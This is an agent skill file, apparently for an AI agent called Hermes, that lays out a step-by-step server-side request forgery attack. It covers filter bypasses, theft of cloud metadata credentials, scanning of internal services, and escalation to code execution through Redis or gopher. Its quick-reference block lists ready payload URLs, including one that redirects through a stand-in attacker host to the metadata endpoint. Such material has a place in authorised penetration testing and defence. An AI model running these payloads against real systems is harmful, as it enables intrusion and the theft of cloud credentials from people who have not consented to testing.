---
name: ssrf
description: "Find and chain SSRF into metadata, internal hosts, RCE."
version: 0.1.0
author: SnailSploit / Kai Aizen (original), Hermes Agent (rework)
license: MIT
platforms: [linux, macos, windows]
metadata:
  hermes:
    upstream: https://github.com/SnailSploit/claude-red
    tags: [ssrf, metadata, internal-network, cloud, web]
    related_skills: [sqli-testing, kubernetes-attacks, request-smuggling]
---

# Server-Side Request Forgery

Confirm SSRF, work past the filter, and turn it into something with impact: cloud metadata
credentials, internal service access, or RCE through a reachable admin interface. Bypass
and escalation detail in `references/`.

## When to Use

- A param, header or body field that takes a URL, hostname, IP or webhook target.
- PDF renderers, image proxies, importers, link unfurlers, and SSO callback validators.
- A blind SSRF signal from a collaborator or DNS log.

Don't use for client-side-only redirects, or where the server never makes the request.

## Prerequisites

- An out-of-band listener (collaborator, or a VPS with DNS and HTTP logging).
- The known internal ranges and the cloud provider, so metadata addresses are exact.
- A URL-fetching feature proven to make a request before filter work starts.

## Procedure

1. Prove the fetch with an out-of-band target. Criterion: a DNS or HTTP hit arrives from the
   server's egress IP.
2. Classify the filter by probing: is the scheme checked, the host parsed, DNS resolved
   first, the response body returned (full vs blind). Criterion: filter model written down.
3. Bypass with the class that matches: decimal/octal/hex IPs, `@`-authority confusion,
   redirects from an owned host, DNS rebinding, IPv6 forms, and trailing-dot hostnames.
   Criterion: an internal address reached.
4. Hit metadata: `169.254.169.254` (AWS/GCP/Azure variants differ), or the provider's
   documented endpoint, and extract the token or key. Criterion: credentials returned.
5. Enumerate internal services reachable from that vantage point: Redis, Elasticsearch,
   Consul, kubelet, Docker API, admin panels. Criterion: a service list with versions.
6. Escalate: an unauthenticated internal admin API, Redis `CONFIG SET` to a webroot, or Gopher
   to craft a protocol request. Criterion: one impact beyond read access.

## Quick Reference

```
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://metadata.google.internal/computeMetadata/v1/ (Metadata-Flavor: Google)
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=...
http://2130706433/            # 127.0.0.1 decimal
http://[::ffff:127.0.0.1]/
http://attacker.tld/redirect?to=http://169.254.169.254/
gopher://127.0.0.1:6379/_INFO
```

## Pitfalls

- Blind SSRF with no body return still has impact for internal port scanning; do not discard it.
- Metadata endpoints require a header on GCP and Azure; a plain GET returns 403 and looks dead.
- IMDSv2 on AWS needs a `PUT` for the token. Look for a method-override parameter.
- A filter may resolve DNS first (blocklist on the resolved IP), which defeats `@` tricks and
  makes rebinding the only route.
- Redirects are followed by many fetchers and ignored by others; test before relying on it.
- `gopher://` is disabled in most modern runtimes; check the client library version first.

## Verification

- The out-of-band listener logs a hit for each claimed fetch.
- Metadata credentials are valid against the provider CLI (`aws sts get-caller-identity`).
- Internal service responses include a banner or version, not a generic gateway error.

## References

_Read only the references the current step needs, one or two at a time._

| File | Topic |
|---|---|
| `references/06-mechanisms.md` | Where SSRF appears |
| `references/07-hunt.md` | Finding candidates |
| `references/08-bypass-techniques.md` | Filter bypasses |
| `references/09-vulnerabilities.md` | Impact classes |
| `references/10-methodologies.md` | Method per service |
| `references/11-escalate.md` | Escalation chains |
| `references/12-remediation-recommendations.md` | Fixes |
| `references/13-real-world-examples.md` | Case examples |
| `references/14-framework-specific-ssrf.md` | Framework sinks |
